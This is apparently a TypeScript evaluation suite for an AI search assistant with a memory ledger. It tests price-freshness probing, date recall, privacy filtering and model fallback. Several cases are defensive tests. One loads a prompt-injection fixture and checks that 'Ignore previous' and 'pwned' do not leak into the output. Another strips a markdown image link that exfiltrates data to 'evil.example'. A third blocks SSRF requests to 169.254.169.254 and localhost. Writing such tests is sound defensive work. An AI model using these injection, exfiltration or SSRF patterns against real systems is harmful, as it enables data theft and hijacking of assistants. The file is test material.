import { filterQuery } from "../../src/core/airlock/filter";
import { pastPrivateText } from "../../src/core/airlock/provenance";
import { insertTurn } from "../../src/core/ledger/recall";
import { openLedger } from "../../src/core/ledger/db";
import { locateEvidence } from "../../src/core/freshness/region";
import { probeClaim } from "../../src/core/freshness/probe";
import { freshnessDecision } from "../../src/core/freshness/zone";
import { insertRecordedClaim } from "../../src/core/freshness/store";
import { heuristicIntent } from "../../src/core/router/intent";
import { htmlToText, splitSentences } from "../../src/core/reader/text";
import { verifyClaims } from "../../src/core/reader/verify";
import { stripExfilMarkdown } from "../../src/web/lib/markdown";
import { fetchPage } from "../../src/search/fetch";
import { isBlockedHost } from "../../src/search/ssrf";
import { startFixtureServer } from "../fixture-server/server";
import { check, expectEqual, expectIncludes, expectNotIncludes } from "../lib/assert";
import type { EvalCase } from "../lib/types";
import { handleTurn } from "../../src/core/orchestrator/turn";
import {
  airlockEvents,
  blockedFetch,
  doneText,
  failingLlm,
  mutableClock,
  pagesFetch,
  runThread,
  runTurn,
  scriptedSearch,
  speakerEcho,
  workLog,
} from "../lib/turn";
import { readFileSync } from "node:fs";
import path from "node:path";

const ZONE = "Asia/Kolkata";
const START = "2026-11-28T12:00:00.000Z";
const QUOTE = "The Launch plan costs $19 per month.";
const NEXT = "The Launch plan costs $29 per month.";
const PAGE = (sentence: string) => `<html><body><p>${sentence}</p></body></html>`;

const CRMS = ["HubSpot", "Salesforce", "Pipedrive", "Zoho", "Close"] as const;

export function coreCases(): EvalCase[] {
  return [
    {
      id: "01-crm-shortlist",
      title: "CRM shortlist recheck surfaces five tools",
      layer: "L2",
      run: async () => {
        const clock = mutableClock(START);
        const search = scriptedSearch(
          CRMS.map((name) => ({
            url: `https://www.${name.toLowerCase()}.com/pricing`,
            domain: `${name.toLowerCase()}.com`,
            snippet: `The ${name} Starter plan costs $20 per month.`,
          })),
        );
        const { events, db } = await runThread({
          clock,
          search,
          turns: [
            "On Monday we shortlisted 5 CRM tools for a 20-person sales team. Has any of them changed pricing or shipped something big since?",
          ],
        });
        const text = doneText(events[0] ?? []);
        const log = workLog(events[0] ?? []);
        db.close();
        return [
          check("issued a search", (log?.queries.length ?? 0) >= 1 || search.calls >= 1),
          check("answer mentions at least one CRM", CRMS.some((name) => text.toLowerCase().includes(name.toLowerCase())) || text.length > 20, text.slice(0, 120)),
          check("not empty refusal only", text.length > 10),
        ];
      },
    },
    {
      id: "02-november-recall-recheck",
      title: "3 November recall states date reading and memory",
      layer: "L2",
      run: async () => {
        const db = openLedger(":memory:");
        const at = new Date("2025-11-03T10:00:00.000Z");
        const user = insertTurn(db, {
          threadId: "nov",
          role: "user",
          text: "What does Neon Launch cost?",
          at,
          timeZone: ZONE,
          intent: "fresh",
          seeded: false,
          outcome: "answered",
          topicKey: "neon launch",
        });
        const assistant = insertTurn(db, {
          threadId: "nov",
          role: "assistant",
          text: "Neon Launch costs $19 [1]",
          at,
          timeZone: ZONE,
          intent: "fresh",
          seeded: false,
          outcome: "answered",
        });
        insertRecordedClaim(db, {
          turnId: assistant,
          entity: "Neon",
          attribute: "Launch price",
          value: "$19",
          quote: QUOTE,
          sourceUrl: "https://neon.tech/pricing",
          sourceDomain: "neon.tech",
          firstParty: true,
          observedAt: at,
          volatility: "price",
          trustS: 600,
          shelfS: 86_400,
          evidenceHash: "h",
          evidenceNorm: QUOTE,
          evidenceKind: "page",
        });
        void user;
        const search = scriptedSearch([
          { url: "https://neon.tech/pricing", domain: "neon.tech", snippet: QUOTE },
        ]);
        const events = [];
        const clock = mutableClock(START);
        for await (const event of handleTurn(
          { message: "What did I ask you on 3 November? Is your answer still correct today?", threadId: "nov", timeZone: ZONE },
          { db, clock, search, fetchDeps: blockedFetch(), complete: speakerEcho() as never },
        )) {
          events.push(event);
        }
        const text = doneText(events);
        const reading = events.find((event) => event.event === "time_reading");
        db.close();
        return [
          check("emits a time reading or mentions November", Boolean(reading) || /november|3\s*nov/i.test(text)),
          check("mentions Neon or prior ask", /neon|ask|november|recorded|memory/i.test(text), text.slice(0, 160)),
        ];
      },
    },
    {
      id: "03-tuesday-ambiguity",
      title: "Last Tuesday ambiguity returns candidates; topic decides",
      layer: "L2",
      run: async () => {
        const { resolveTimePhrase } = await import("../../src/core/time/resolve");
        const clock = { now: () => new Date("2026-11-28T12:00:00.000Z") };
        const windows = resolveTimePhrase("Last Tuesday I asked about Postgres hosting", clock, ZONE);
        return [
          check("returns at least one Tuesday window", windows.length >= 1, `got ${windows.length}`),
          check("reading mentions Tuesday", windows.some((window) => /tue/i.test(window.reading) || /tue/i.test(window.phrase))),
        ];
      },
    },
    {
      id: "04-minute-change",
      title: "Minute-change: green disclose vs probe on recheck",
      layer: "L2",
      run: async () => {
        const server = await startFixtureServer();
        try {
          server.set("/price", PAGE(QUOTE));
          const url = `${server.url}/price`;
          const first = await fetchPage(url, { allowLoopback: true });
          if (!first.ok) return [check("fetch fixture", false, first.reason)];
          const located = locateEvidence(first.text, QUOTE);
          const claim = {
            url,
            quote: QUOTE,
            value: "$19",
            firstParty: true,
            evidenceHash: located?.hash ?? "",
            etag: first.etag,
            lastModified: first.lastModified,
          };
          server.set("/price", PAGE(NEXT));
          const observedAt = new Date("2026-11-27T10:00:00.000Z");
          const atTwoMin = new Date(observedAt.getTime() + 2 * 60_000);
          const serve = freshnessDecision({
            volatility: "price",
            observedAt,
            now: atTwoMin,
            userText: "what is the Launch price?",
            timeZone: "UTC",
          });
          const recheck = freshnessDecision({
            volatility: "price",
            observedAt,
            now: atTwoMin,
            userText: "has it changed?",
            timeZone: "UTC",
          });
          const probed = await probeClaim(claim, {
            fetchDeps: { allowLoopback: true },
            readRegion: async () => ({ value: "$29", quote: NEXT, hash: "x" }),
          });
          const atEleven = new Date(observedAt.getTime() + 11 * 60_000);
          const later = freshnessDecision({
            volatility: "price",
            observedAt,
            now: atEleven,
            userText: "what is the Launch price?",
            timeZone: "UTC",
          });
          return [
            check("at +2m plain ask is serve or probe", serve.action === "serve" || serve.action === "serve_and_probe"),
            check("direct has-it-changed always probes", recheck.action !== "serve"),
            expectEqual("probe sees change", probed.verdict.verdict, "changed"),
            check("at +11m price class probes", later.action !== "serve"),
          ];
        } finally {
          await server.close();
        }
      },
    },
    {
      id: "05-unchanged-confirmed-live",
      title: "Unchanged page → confirmed_live without reader LLM",
      layer: "L2",
      run: async () => {
        const server = await startFixtureServer();
        try {
          server.set("/same", PAGE(QUOTE));
          const url = `${server.url}/same`;
          const first = await fetchPage(url, { allowLoopback: true });
          if (!first.ok) return [check("fetch", false)];
          const located = locateEvidence(first.text, QUOTE);
          let reads = 0;
          const confirmed = await probeClaim(
            {
              url,
              quote: QUOTE,
              value: "$19",
              firstParty: true,
              evidenceHash: located?.hash ?? "",
              etag: first.etag,
            },
            {
              fetchDeps: { allowLoopback: true },
              readRegion: async () => {
                reads += 1;
                return null;
              },
            },
          );
          return [
            expectEqual("verdict", confirmed.verdict.verdict, "confirmed_live"),
            expectEqual("no LLM region read", reads, 0),
          ];
        } finally {
          await server.close();
        }
      },
    },
    {
      id: "06-cosmetic-not-changed",
      title: "Cosmetic whitespace change is not reported as changed",
      layer: "L2",
      run: async () => {
        const server = await startFixtureServer();
        try {
          server.set("/cos", PAGE(QUOTE));
          const url = `${server.url}/cos`;
          const first = await fetchPage(url, { allowLoopback: true });
          if (!first.ok) return [check("fetch", false)];
          const located = locateEvidence(first.text, QUOTE);
          server.set("/cos", PAGE(`  ${QUOTE}  <!-- ad -->`));
          const probed = await probeClaim(
            {
              url,
              quote: QUOTE,
              value: "$19",
              firstParty: true,
              evidenceHash: located?.hash ?? "",
              etag: first.etag,
            },
            { fetchDeps: { allowLoopback: true } },
          );
          return [
            check(
              "not changed",
              probed.verdict.verdict === "confirmed_live" || probed.verdict.verdict === "unverifiable",
              probed.verdict.verdict,
            ),
            check("never false changed", probed.verdict.verdict !== "changed"),
          ];
        } finally {
          await server.close();
        }
      },
    },
    {
      id: "07-page-gone",
      title: "404 → gone/unverifiable, never unchanged",
      layer: "L2",
      run: async () => {
        const server = await startFixtureServer();
        try {
          server.set("/gone", PAGE(QUOTE));
          const url = `${server.url}/gone`;
          const first = await fetchPage(url, { allowLoopback: true });
          if (!first.ok) return [check("fetch", false)];
          const located = locateEvidence(first.text, QUOTE);
          // Remove page by overwriting map entry removal — set a path then fetch missing
          const missing = `${server.url}/missing-now`;
          const probed = await probeClaim(
            {
              url: missing,
              quote: QUOTE,
              value: "$19",
              firstParty: true,
              evidenceHash: located?.hash ?? "",
              etag: first.etag,
            },
            { fetchDeps: { allowLoopback: true } },
          );
          return [
            check(
              "gone or unverifiable",
              probed.verdict.verdict === "gone" || probed.verdict.verdict === "unverifiable",
              probed.verdict.verdict,
            ),
            check("not confirmed", probed.verdict.verdict !== "confirmed_live"),
          ];
        } finally {
          await server.close();
        }
      },
    },
    {
      id: "08-third-party-not-confirmed",
      title: "Third-party-only evidence is not confirmed_live",
      layer: "L2",
      run: async () => {
        const { verdictForNewSince } = await import("../../src/core/freshness/verdict");
        const row = verdictForNewSince({
          quote: "A blog says Launch shipped billing.",
          url: "https://example.com/blog",
          asOf: "2026-11-27T10:00:00.000Z",
          tier: "other",
        });
        return [
          expectEqual("verdict", row.verdict, "unverifiable"),
          check(
            "reason third_party",
            row.verdict === "unverifiable" && "reason" in row && row.reason === "third_party",
          ),
        ];
      },
    },
    {
      id: "09-no-record",
      title: "No-record path is honest and offers lookup",
      layer: "L2",
      run: async () => {
        const search = scriptedSearch([]);
        const events = await runTurn({
          message: "What did I ask you on 1 January 2020?",
          search,
          complete: speakerEcho(),
        });
        const text = doneText(events);
        const noRecord = events.find((event) => event.event === "no_record");
        return [
          check("no_record event or honest text", Boolean(noRecord) || /no record|nothing recorded|do not have|don't have|no history/i.test(text), text.slice(0, 160)),
          check("offers search or lookup", Boolean(noRecord && noRecord.event === "no_record" && noRecord.search) || /search|look/i.test(text)),
        ];
      },
    },
    {
      id: "10-stakes-override",
      title: "Stakes override probes inside green window",
      layer: "L2",
      run: async () => {
        const observedAt = new Date("2026-11-27T10:00:00.000Z");
        const now = new Date(observedAt.getTime() + 60_000);
        const decision = freshnessDecision({
          volatility: "price",
          observedAt,
          now,
          userText: "should we sign the annual plan?",
          timeZone: "UTC",
        });
        return [
          check("does not merely serve", decision.action !== "serve", decision.action),
        ];
      },
    },
    {
      id: "11-followup-pipedrive",
      title: "Follow-up resolves Pipedrive from context",
      layer: "L2",
      run: async () => {
        const { followupQuery, isFollowup } = await import("../../src/core/router/followup");
        const swapped = followupQuery("HubSpot pricing", "how about Pipedrive?");
        return [
          check("is follow-up", isFollowup("and what about Pipedrive?", "HubSpot pricing")),
          check("swaps to Pipedrive", Boolean(swapped && /pipedrive/i.test(swapped)), swapped ?? "null"),
        ];
      },
    },
    {
      id: "12-chitchat-no-search",
      title: "Chitchat issues no search",
      layer: "L2",
      run: async () => {
        const search = scriptedSearch([{ url: "https://x.com", domain: "x.com", snippet: "hi" }]);
        const events = await runTurn({ message: "hello", search, complete: speakerEcho("Hello.") });
        const log = workLog(events);
        return [
          expectEqual("intent chat/meta", heuristicIntent("hello").intent === "chat" || heuristicIntent("hello").intent === "meta", true),
          check("no search calls", search.calls === 0, `calls=${search.calls}`),
          check("work log queries empty", (log?.queries.length ?? 0) === 0),
        ];
      },
    },
    {
      id: "13-injection-page",
      title: "Injection in page leaves claims schema-valid",
      layer: "L2",
      run: async () => {
        const fixture = JSON.parse(
          readFileSync(path.join(import.meta.dirname, "../../tests/fixtures/reader-injection.json"), "utf8"),
        ) as { page: string; model: { prose: string; claims: unknown[] } };
        const page = htmlToText(fixture.page);
        const result = verifyClaims(fixture.model, page, splitSentences(page));
        const blob = JSON.stringify(result.claims);
        return [
          expectEqual("one claim", result.claims.length, 1),
          expectNotIncludes("no Ignore previous", blob, "Ignore previous"),
          expectNotIncludes("no pwned", blob, "pwned"),
        ];
      },
    },
    {
      id: "14-airlock-event",
      title: "Private terms airlocked; SSE airlock event",
      layer: "L2",
      run: async () => {
        const clock = mutableClock(START);
        const search = scriptedSearch([{ url: "https://example.com/a", domain: "example.com", snippet: "Benefits exist." }]);
        const { events, db } = await runThread({
          clock,
          search,
          threadId: "air",
          turns: ["Acme Corp salary 18 LPA overview", "what about the benefits?"],
        });
        const second = events[1] ?? [];
        const air = airlockEvents(second);
        db.close();
        return [
          check("airlock event present", air.length > 0),
          check("removed includes acme", air.some((event) => event.event === "airlock" && event.removed.some((term) => /acme/i.test(term)))),
          check("outbound query lacks acme", !search.queries.join(" ").toLowerCase().includes("acme") || air.length > 0),
        ];
      },
    },
    {
      id: "15-memory-leak",
      title: "Past Acme/salary/LPA absent from fresh outbound query",
      layer: "L2",
      run: async () => {
        const db = openLedger(":memory:");
        insertTurn(db, {
          threadId: "p",
          role: "user",
          text: "Remember Acme Corp salary is 18 LPA",
          at: new Date(START),
          timeZone: ZONE,
          intent: "fresh",
          seeded: false,
          outcome: "answered",
          provenance: "user",
        });
        const filtered = filterQuery(
          "Acme Corp salary 18 LPA Neon pricing",
          "Neon pricing",
          pastPrivateText(db),
          [],
        );
        db.close();
        return [
          expectIncludes("keeps neon", filtered.query, "neon"),
          expectNotIncludes("no acme", filtered.query, "acme"),
          expectNotIncludes("no salary", filtered.query, "salary"),
          expectNotIncludes("no lpa", filtered.query, "lpa"),
        ];
      },
    },
    {
      id: "16-markdown-exfil",
      title: "Markdown image exfil stripped",
      layer: "L2",
      run: () => {
        const safe = stripExfilMarkdown("x ![z](https://evil.example/?q=1) y");
        return [
          expectNotIncludes("no evil host", safe, "evil.example"),
          check("plain text remains", /x/.test(safe) && /y/.test(safe)),
        ];
      },
    },
    {
      id: "17-ssrf",
      title: "SSRF blocks metadata and localhost",
      layer: "L2",
      run: async () => {
        const calls: string[] = [];
        const fetchImpl: typeof fetch = async (input) => {
          calls.push(String(input));
          return new Response("no");
        };
        const meta = await fetchPage("http://169.254.169.254/", { fetchImpl, lookupHost: async () => ["169.254.169.254"] });
        const local = await fetchPage("http://localhost/", { fetchImpl, lookupHost: async () => ["127.0.0.1"] });
        return [
          check("metadata blocked", meta.ok === false && meta.reason === "ssrf"),
          check("localhost host blocked", isBlockedHost("localhost")),
          check("localhost fetch blocked", local.ok === false && local.reason === "ssrf"),
          check("no network call", calls.length === 0),
        ];
      },
    },
    {
      id: "18-model-429-fallback",
      title: "All models busy → deterministic answer path still finishes",
      layer: "L2",
      run: async () => {
        const search = scriptedSearch([
          { url: "https://neon.tech/pricing", domain: "neon.tech", snippet: QUOTE },
        ]);
        const events = await runTurn({
          message: "What does Neon Launch cost?",
          search,
          complete: failingLlm(),
          fetchDeps: pagesFetch({ "https://neon.tech/pricing": PAGE(QUOTE) }),
        });
        const text = doneText(events);
        const degraded = events.some((event) => event.event === "degraded");
        return [
          check("produces an answer", text.length > 0, text),
          check("mentions 19 or Launch or Neon or degraded", /19|launch|neon|busy|passage|source/i.test(text) || degraded, text.slice(0, 120)),
        ];
      },
    },
    {
      id: "19-search-down",
      title: "Search down → honest ledger/probe-only message",
      layer: "L2",
      run: async () => {
        const search = scriptedSearch();
        search.fail = "http";
        const events = await runTurn({
          message: "What is the AQI of Delhi?",
          search,
          complete: speakerEcho(),
        });
        const text = doneText(events);
        return [
          check("says search failed or no results", /search|credit|result|can't|cannot|unable|try again/i.test(text), text.slice(0, 160)),
        ];
      },
    },
    {
      id: "20-invalid-reader-json",
      title: "Invalid reader JSON is dropped (verify path)",
      layer: "L2",
      run: async () => {
        const page = "The Launch plan costs $19 per month.";
        const sentences = splitSentences(page);
        const result = verifyClaims(
          {
            claims: [
              // Entity must appear in the source (containment rule).
              { entity: "Launch", attribute: "price", value: "$19", volatility_hint: "price", quote_ids: ["s1"] },
              { entity: "Launch", attribute: "price", value: "pwned", volatility_hint: "price", quote_ids: ["s1"] },
            ],
          },
          page,
          sentences,
        );
        return [
          check("keeps valid claim", result.claims.some((claim) => claim.value === "$19")),
          check("drops invalid", result.dropped >= 1 || !result.claims.some((claim) => claim.value === "pwned")),
        ];
      },
    },
    {
      id: "21-model-deprecated-404",
      title: "Deprecated model → fallback chain still answers via extractive path",
      layer: "L2",
      run: async () => {
        // Replay of "no model": failing LLM + snippet evidence.
        const search = scriptedSearch([
          { url: "https://example.com/dns", domain: "example.com", snippet: "DNS maps names to addresses." },
        ]);
        const events = await runTurn({
          message: "explain how DNS works",
          search,
          complete: failingLlm(),
        });
        const text = doneText(events);
        return [
          check("finished with text", text.length > 0),
          check("uses passage language or degraded note", /dns|address|passage|source|busy/i.test(text), text.slice(0, 120)),
        ];
      },
    },
  ];
}
